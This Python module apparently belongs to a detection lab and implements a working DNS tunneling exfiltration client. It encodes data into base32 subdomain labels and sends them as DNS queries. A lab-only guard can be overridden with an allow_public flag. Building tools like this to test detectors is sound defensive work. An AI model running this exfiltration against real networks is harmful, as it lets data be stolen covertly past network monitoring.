"""DNS tunneling / exfiltration client (lab only).

Encodes arbitrary bytes into base32 subdomain labels under an attacker-controlled
domain and sends them as DNS queries. This is the offensive half of the loop:
run it against your own sinkhole and ``detect/exfil.py`` lights up. The encoder
and decoder are exposed separately so a test can prove the round-trip without
touching the network, and the sender goes through :mod:`offensive.guard`.

Wire shape per query:  ``<seq-hex>.<base32-chunk>.<domain>``  (default qtype TXT)
The sequence label lets a receiver reassemble chunks in order; the base32 chunk
is a long, high-entropy label, which is exactly the tunneling signature.
"""

from __future__ import annotations

import base64
import socket
from dataclasses import dataclass

from dnslib import QTYPE, DNSRecord

from offensive.guard import require_lab_target

DEFAULT_LABEL_LEN = 50


def encode_payload(data: bytes, domain: str, label_len: int = DEFAULT_LABEL_LEN) -> list[str]:
    """Encode ``data`` into a list of query names under ``domain``."""
    if not 1 <= label_len <= 63:
        raise ValueError("label_len must be between 1 and 63")
    b32 = base64.b32encode(data).decode("ascii").rstrip("=").lower()
    chunks = [b32[i:i + label_len] for i in range(0, len(b32), label_len)] or [""]
    return [f"{seq:x}.{chunk}.{domain}" for seq, chunk in enumerate(chunks)]


def decode_names(names, domain: str) -> bytes:
    """Reverse :func:`encode_payload`: reassemble query names back into bytes."""
    suffix = "." + domain.rstrip(".").lower()
    pairs: list[tuple[int, str]] = []
    for name in names:
        core = name.rstrip(".").lower()
        if core.endswith(suffix):
            core = core[: -len(suffix)]
        seq_str, _, chunk = core.partition(".")
        pairs.append((int(seq_str, 16), chunk))
    pairs.sort(key=lambda p: p[0])
    b32 = "".join(chunk for _, chunk in pairs).upper()
    padding = "=" * (-len(b32) % 8)
    return base64.b32decode(b32 + padding)


@dataclass
class TunnelResult:
    """How many tunneling queries were sent and how many drew a response."""

    sent: int
    answered: int
    domain: str


def send(
    data: bytes,
    domain: str,
    host: str = "127.0.0.1",
    port: int = 5353,
    qtype: str = "TXT",
    label_len: int = DEFAULT_LABEL_LEN,
    timeout: float = 2.0,
    allow_public: bool = False,
) -> TunnelResult:
    """Exfiltrate ``data`` by querying ``host:port`` for encoded names.

    Refuses non-lab targets unless ``allow_public`` is set (the CLI's
    ``--i-understand-lab``). Returns counts, not the payload, since a real
    tunnel's answers would be carried in the responses.
    """
    require_lab_target(host, override=allow_public)
    names = encode_payload(data, domain, label_len)
    qt = getattr(QTYPE, qtype)
    answered = 0
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        for name in names:
            query = DNSRecord.question(name, qtype).pack()
            sock.sendto(query, (host, port))
            try:
                sock.recvfrom(65535)
                answered += 1
            except socket.timeout:
                pass
    return TunnelResult(sent=len(names), answered=answered, domain=domain)
